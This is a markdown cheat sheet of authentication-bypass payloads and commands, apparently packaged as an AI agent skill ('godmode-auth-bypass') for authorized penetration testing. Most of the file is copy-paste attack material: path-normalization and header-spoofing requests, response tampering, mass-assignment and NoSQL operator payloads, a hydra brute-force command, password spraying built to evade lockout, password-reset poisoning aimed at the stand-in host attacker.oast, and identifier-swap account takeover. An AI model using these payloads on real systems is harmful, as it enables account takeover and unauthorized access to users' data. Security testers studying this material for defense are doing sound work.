# Authentication-Bypass Arsenal — `godmode-auth-bypass`

Exhaustive, copy-paste set for authorized auth-flow testing. `SKILL.md` carries the curated subset and methodology. Use test accounts you control; throttle brute-force to agreed limits; never lock out or take over real users.

---

## 1. Forced browsing / access-control-at-the-door

```text
# Request post-auth endpoints with no / partial / wrong session:
GET /admin        GET /admin/        GET /admin;        GET /admin.json      GET /admin.;/
GET /api/admin/users          GET /dashboard?__proto__[admin]=1
# Method / verb tricks
POST /admin (when GET is gated)    HEAD /admin    PUT/PATCH on a read-gated resource
X-HTTP-Method-Override: GET        X-Original-URL: /admin     X-Rewrite-URL: /admin
# Path normalization / proxy confusion
/%2e/admin   /./admin   //admin   /admin/..;/admin   /app/..%2fadmin   /%2561dmin
# Header-based trust
X-Forwarded-For: 127.0.0.1    X-Forwarded-Host: localhost    X-Custom-IP-Authorization: 127.0.0.1
Referer: https://app/admin    X-Original-URL: /admin
```

## 2. Response / status manipulation (client-trusting flows)

```text
{"success":false}      -> {"success":true}
{"authenticated":false}-> {"authenticated":true}
{"mfa_required":true}  -> {"mfa_required":false}
{"role":"user"}        -> {"role":"admin"}
{"next":"/2fa"}        -> {"next":"/dashboard"}
HTTP/1.1 302 /login    -> HTTP/1.1 200 (+ honor Set-Cookie client-side)
HTTP/1.1 401           -> HTTP/1.1 200
```
Only a finding once a SUBSEQUENT request actually returns gated data as the authenticated user.

## 3. Step skipping / multi-step flow

```text
POST /login (valid creds)  -> intermediate token
# then jump straight to the post-auth / post-2FA endpoint, reusing the intermediate token:
GET /account   GET /dashboard   GET /api/me   POST /checkout
# Or call the final-session endpoint without the OTP step succeeding (see godmode-mfa-bypass).
```

## 4. Parameter manipulation / mass assignment

```text
# At login, register, or profile-update:
&role=admin   &isAdmin=true   &is_admin=1   &admin=true   &email_verified=true
&account_type=premium   &verified=1   &group=administrators   &permissions[]=*
&user[role]=admin   {"role":"admin"}   {"roles":["admin"]}   {"isAdmin":true}
# Type juggling / loose compares:
password[]=x      user[]=admin      {"password":{"$ne":null}}    {"password":{"$gt":""}}
password=0e1234 (magic-hash collision on == )    &password=   (empty, omit entirely)
```

## 5. Default & weak credentials

```bash
# Product-specific defaults FIRST (device manual), then a short high-signal list.
hydra -L users.txt -P top-passwords.txt target https-post-form \
  "/login:user=^USER^&pass=^PASS^:F=Invalid"          # tune the failure string EXACTLY
# Common defaults: admin:admin  admin:password  admin:<product>  root:root  <vendor>:<vendor>
```

## 6. Username enumeration signals

```text
- error text: "no such user" vs "wrong password"
- response length/time: password hashing runs only for valid users -> timing oracle
- signup: "email already registered"
- reset: "we sent an email" vs "user not found"
- HTTP status / redirect differences on valid vs invalid user
- rate-limit/lockout triggers only for real accounts
```

## 7. Password spraying & lockout dodge

```text
# Spray ONE password across MANY users (dodges per-account lockout); wait out windows:
round1: Spring2026!     round2: <Company>2026!     round3: Welcome1
# See bypasses.md for the full rate-limit/lockout bypass ladder.
```

## 8. Password-reset attacks

```text
# Host-header poisoning (reset link built from Host/X-Forwarded-Host):
POST /forgot-password      Host: attacker.oast
POST /forgot-password      Host: target, X-Forwarded-Host: attacker.oast
POST /forgot-password      X-Forwarded-Host: attacker.oast
POST /forgot-password      Host: target, X-Forwarded-Host: target, X-Forwarded-Host: attacker.oast  (dup)
POST /forgot-password      Host: target(:80)@attacker.oast
# Also: Referer leak if the reset page loads 3rd-party JS; token in the Referer header.
# Token weaknesses:
- predictable (sequential, timestamp-seeded, short, MD5(email), base64(email:ts))
- not bound to the user; reusable after use; no expiry
- IDOR: use YOUR valid token but change the account identifier in the confirm step
# Identifier swap in the reset-confirm step:
POST /reset-confirm  token=<yours>&email=<victim>     &user_id=<victim>     &account=<victim>
# Email-change takeover: change "email" without re-auth; or race email-change vs verification.
```

## 9. Registration / verification bypass

```text
# Email-verification bypass:
- access gated features before verifying
- forge/guess the verify token (same entropy checks as reset tokens)
- register victim@target BEFORE they do (pre-account takeover) -> later SSO merges in
# Role self-assignment at signup: &role=admin ; or POST to an internal/admin signup route.
# Email normalization collisions:
victim@target.com  ==  victim+x@target.com  ==  VICTIM@target.com  ==  victim@target.com.  ==
vi.ctim@gmail.com (dotted)  ==  "victim"@target.com (quoted)  ==  victim@target.com%00
```

## 10. Race conditions (modern)

```text
# Single-packet attack (HTTP/2) to beat a check-then-act auth window:
- parallel OTP submissions before the attempt counter persists (see godmode-mfa-bypass / godmode-race-condition)
- parallel reset-confirm + email-change to bind your reset to a victim identifier
- coupon/limit style: two "first login" or "claim admin" requests in one packet
Turbo Intruder: race-single-packet-attack.py template.
```
